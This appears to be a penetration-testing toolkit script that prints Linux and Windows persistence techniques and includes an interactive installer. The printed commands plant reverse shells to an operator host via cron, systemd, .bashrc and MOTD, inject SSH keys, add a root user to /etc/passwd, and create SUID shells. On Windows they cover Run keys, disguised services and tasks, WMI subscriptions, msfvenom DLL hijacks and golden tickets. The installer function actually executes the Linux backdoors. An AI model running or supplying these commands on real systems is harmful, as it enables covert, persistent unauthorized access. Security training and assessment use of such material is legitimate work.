#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Persistence Reference (Linux & Windows)
#
# Usage:
#   ./persistence.sh [linux|windows|all]
#   ./persistence.sh linux install  # interactive installer
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

MODE="${1:-all}"
ACTION="${2:-show}"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║         PERSISTENCE REFERENCE (Linux & Windows)         ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"

# ─────────────────────────────────────────────
# LINUX PERSISTENCE
# ─────────────────────────────────────────────
show_linux() {
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${CYAN}        LINUX PERSISTENCE TECHNIQUES           ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"

    label "1. CRONTAB (Most Common)"
    echo "  # Current user:"
    echo "  (crontab -l 2>/dev/null; echo '* * * * * bash -c \"bash -i >& /dev/tcp/LHOST/LPORT 0>&1\"') | crontab -"
    echo
    echo "  # Root crontab (needs root):"
    echo "  echo '* * * * * root bash -c \"bash -i >& /dev/tcp/LHOST/LPORT 0>&1\"' >> /etc/crontab"
    echo
    echo "  # Every minute, restartable:"
    echo "  echo '@reboot bash -c \"bash -i >& /dev/tcp/LHOST/LPORT 0>&1\"' | crontab -"
    echo "  echo '*/5 * * * * /tmp/.backdoor.sh' | crontab -"

    label "2. SSH KEY INJECTION"
    echo "  # Inject your public key into target's authorized_keys:"
    echo "  mkdir -p ~/.ssh && chmod 700 ~/.ssh"
    echo "  echo 'ssh-rsa AAAA... attacker@kali' >> ~/.ssh/authorized_keys"
    echo "  chmod 600 ~/.ssh/authorized_keys"
    echo
    echo "  # For root (if you can write to /root/):"
    echo "  mkdir -p /root/.ssh"
    echo "  cat /tmp/attacker_id_rsa.pub >> /root/.ssh/authorized_keys"
    echo
    echo "  # Generate key on Kali first:"
    echo "  ssh-keygen -t rsa -f /tmp/cpent_key -N ''"
    echo "  # Then connect: ssh -i /tmp/cpent_key root@TARGET"

    label "3. SYSTEMD SERVICE"
    echo "  cat > /etc/systemd/system/update-notifier.service << 'EOF'"
    echo "  [Unit]"
    echo "  Description=System Update Notifier"
    echo "  After=network.target"
    echo
    echo "  [Service]"
    echo "  ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1'"
    echo "  Restart=always"
    echo "  RestartSec=30"
    echo
    echo "  [Install]"
    echo "  WantedBy=multi-user.target"
    echo "  EOF"
    echo "  systemctl daemon-reload"
    echo "  systemctl enable update-notifier.service"
    echo "  systemctl start update-notifier.service"

    label "4. BASHRC / PROFILE BACKDOOR"
    echo "  # Executes on every bash login:"
    echo "  echo 'bash -c \"bash -i >& /dev/tcp/LHOST/LPORT 0>&1\" &' >> ~/.bashrc"
    echo "  echo 'bash -c \"bash -i >& /dev/tcp/LHOST/LPORT 0>&1\" &' >> ~/.bash_profile"
    echo "  echo 'bash -c \"bash -i >& /dev/tcp/LHOST/LPORT 0>&1\" &' >> /etc/bash.bashrc"
    echo
    echo "  # Stealthy alias in .bashrc:"
    echo "  echo 'alias sudo=\"sudo;bash -i >& /dev/tcp/LHOST/LPORT 0>&1\"' >> ~/.bashrc"

    label "5. /ETC/PASSWD BACKDOOR"
    echo "  # Add root-equivalent user (if /etc/passwd is writable):"
    echo "  # Generate hash: openssl passwd -1 -salt xyz 'mypassword'"
    echo "  echo 'backdoor:\$1\$xyz\$hash:0:0:root:/root:/bin/bash' >> /etc/passwd"
    echo "  # Login: su backdoor (or ssh backdoor@TARGET)"

    label "6. SUID SHELL"
    echo "  # Copy bash to /tmp and set SUID (requires current root access):"
    echo "  cp /bin/bash /tmp/.bash && chmod +s /tmp/.bash"
    echo "  # Execute later (even as low-priv user):"
    echo "  /tmp/.bash -p"
    echo "  id  # should show uid=0(root)"

    label "7. MOTD BACKDOOR (Ubuntu/Debian)"
    echo "  echo 'bash -c \"bash -i >& /dev/tcp/LHOST/LPORT 0>&1\" &' > /etc/update-motd.d/99-backdoor"
    echo "  chmod +x /etc/update-motd.d/99-backdoor"
    echo "  # Executes every time someone SSHs in"

    label "8. LD_PRELOAD PERSISTENT"
    echo "  # Compile a .so that spawns a shell, add to /etc/ld.so.preload:"
    echo "  echo '/tmp/inject.so' >> /etc/ld.so.preload"
    echo "  # Executes when ANY dynamic binary is run (very noisy)"
}

# ─────────────────────────────────────────────
# WINDOWS PERSISTENCE
# ─────────────────────────────────────────────
show_windows() {
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${CYAN}       WINDOWS PERSISTENCE TECHNIQUES          ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"

    label "1. REGISTRY RUN KEYS"
    echo "  # HKCU (current user, no admin needed):"
    echo "  reg add HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /t REG_SZ /d \"C:\\Temp\\shell.exe\" /f"
    echo
    echo "  # HKLM (all users, needs admin):"
    echo "  reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /t REG_SZ /d \"C:\\Temp\\shell.exe\" /f"
    echo
    echo "  # RunOnce (deletes itself after first run):"
    echo "  reg add HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce /v Update /t REG_SZ /d \"C:\\Temp\\shell.exe\" /f"

    label "2. SCHEDULED TASK"
    echo "  # Basic scheduled task (runs every minute as SYSTEM):"
    echo "  schtasks /create /tn \"MicrosoftEdgeUpdate\" /tr \"C:\\Temp\\shell.exe\" /sc minute /mo 1 /ru SYSTEM /f"
    echo
    echo "  # On user logon:"
    echo "  schtasks /create /tn \"OneDriveSync\" /tr \"C:\\Temp\\shell.exe\" /sc onlogon /ru SYSTEM /f"
    echo
    echo "  # PowerShell version:"
    echo '  $action = New-ScheduledTaskAction -Execute "C:\Temp\shell.exe"'
    echo '  $trigger = New-ScheduledTaskTrigger -AtLogOn'
    echo '  Register-ScheduledTask -TaskName "WindowsUpdate" -Action $action -Trigger $trigger -RunLevel Highest -Force'
    echo
    echo "  # List and remove:"
    echo "  schtasks /query /tn MicrosoftEdgeUpdate"
    echo "  schtasks /delete /tn MicrosoftEdgeUpdate /f"

    label "3. WINDOWS SERVICE"
    echo "  # Install as service (runs as SYSTEM):"
    echo "  sc create SvcHost32 binpath= \"C:\\Temp\\shell.exe\" start= auto"
    echo "  sc start SvcHost32"
    echo
    echo "  # Service with description (blend in):"
    echo "  sc create SvcHost32 binpath= \"C:\\Temp\\shell.exe\" start= auto obj= LocalSystem DisplayName= \"Windows Host Service\""
    echo
    echo "  # Cleanup:"
    echo "  sc stop SvcHost32 && sc delete SvcHost32"

    label "4. WMI SUBSCRIPTION (Stealthy, fileless)"
    echo '  # PowerShell WMI event subscription:'
    echo '  $filter = Set-WmiInstance -Namespace "root\subscription" -Class __EventFilter -Arguments @{'
    echo '      Name="UpdateCheck"; EventNamespace="root\cimv2";'
    echo '      QueryLanguage="WQL"; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA '"'"'Win32_PerfFormattedData_PerfOS_System'"'"'"}'
    echo '  $consumer = Set-WmiInstance -Namespace "root\subscription" -Class CommandLineEventConsumer -Arguments @{'
    echo '      Name="UpdateCheck"; CommandLineTemplate="cmd.exe /c C:\Temp\shell.exe"}'
    echo '  Set-WmiInstance -Namespace "root\subscription" -Class __FilterToConsumerBinding -Arguments @{'
    echo '      Filter=$filter; Consumer=$consumer}'

    label "5. STARTUP FOLDER"
    echo "  # Current user (no admin):"
    echo "  copy C:\\Temp\\shell.exe \"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\Update.exe\""
    echo
    echo "  # All users (needs admin):"
    echo "  copy C:\\Temp\\shell.exe \"C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\Update.exe\""

    label "6. DLL HIJACKING (Stealthy)"
    echo "  # Find writable paths in system DLL search order:"
    echo "  # 1. Check for missing DLLs in Process Monitor"
    echo "  # 2. Drop malicious DLL in writable dir before system32"
    echo "  # Common writable: C:\\Python27, C:\\Perl, current directory"
    echo "  msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=PORT -f dll -o missing.dll"

    label "7. GOLDEN TICKET (AD Persistence)"
    echo "  # Requirements: KRBTGT hash (from DCSync or lsass dump)"
    echo "  # On Kali with Impacket:"
    echo "  impacket-ticketer -nthash <KRBTGT_HASH> -domain-sid <DOMAIN_SID> -domain DOMAIN.LOCAL -groups 512 Administrator"
    echo "  export KRB5CCNAME=Administrator.ccache"
    echo "  impacket-psexec -k -no-pass DOMAIN.LOCAL/Administrator@DC_IP"
    echo
    echo "  # Mimikatz (on Windows):"
    echo "  kerberos::golden /user:Administrator /domain:DOMAIN.LOCAL /sid:<SID> /krbtgt:<HASH> /ptt"

    label "8. CLEANUP (Remove Your Persistence)"
    echo "  # Registry:"
    echo "  reg delete HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /f"
    echo "  # Tasks:"
    echo "  schtasks /delete /tn MicrosoftEdgeUpdate /f"
    echo "  # Services:"
    echo "  sc stop SvcHost32 && sc delete SvcHost32"
    echo "  # Files:"
    echo "  del /f C:\\Temp\\shell.exe"
}

# ─────────────────────────────────────────────
# Linux Interactive Install
# ─────────────────────────────────────────────
install_linux_persist() {
    echo
    echo "=== INTERACTIVE LINUX PERSISTENCE INSTALLER ==="
    echo
    read -rp "$(echo -e "${BLUE}[?]${NC} LHOST (your Kali IP): ")" LHOST_P
    read -rp "$(echo -e "${BLUE}[?]${NC} LPORT (your listener port): ")" LPORT_P
    echo
    echo "Persistence method:"
    echo "  1) Crontab (every minute)"
    echo "  2) SSH key injection"
    echo "  3) SUID bash copy"
    echo "  4) .bashrc backdoor"
    read -rp "$(echo -e "${BLUE}[?]${NC} Choice [1-4]: ")" CHOICE

    case "$CHOICE" in
        1)
            (crontab -l 2>/dev/null; echo "* * * * * bash -c 'bash -i >& /dev/tcp/${LHOST_P}/${LPORT_P} 0>&1'") | crontab -
            ok "Crontab backdoor installed. Fires every minute to ${LHOST_P}:${LPORT_P}"
            ;;
        2)
            mkdir -p ~/.ssh && chmod 700 ~/.ssh
            echo
            warn "Paste your Kali public key (cat ~/.ssh/id_rsa.pub on Kali), then press Enter + Ctrl+D:"
            cat >> ~/.ssh/authorized_keys
            chmod 600 ~/.ssh/authorized_keys
            ok "SSH key injected into ~/.ssh/authorized_keys"
            ;;
        3)
            cp /bin/bash /tmp/.systemd-priv 2>/dev/null || cp /bin/sh /tmp/.systemd-priv
            chmod +s /tmp/.systemd-priv 2>/dev/null && ok "SUID shell at /tmp/.systemd-priv (run: /tmp/.systemd-priv -p)" || warn "chmod +s failed - needs root"
            ;;
        4)
            echo "bash -c 'bash -i >& /dev/tcp/${LHOST_P}/${LPORT_P} 0>&1' &" >> ~/.bashrc
            ok ".bashrc backdoor installed. Fires on next login."
            ;;
        *)
            warn "Invalid choice."
            ;;
    esac
}

# ─────────────────────────────────────────────
# Dispatch
# ─────────────────────────────────────────────
case "${MODE,,}" in
    linux)
        show_linux
        if [[ "${ACTION,,}" == "install" ]]; then
            install_linux_persist
        fi
        ;;
    windows) show_windows ;;
    all)     show_linux; show_windows ;;
    *) echo "Usage: $0 [linux|windows|all] [show|install]"; exit 1 ;;
esac

echo
ok "For Linux interactive install: $0 linux install"
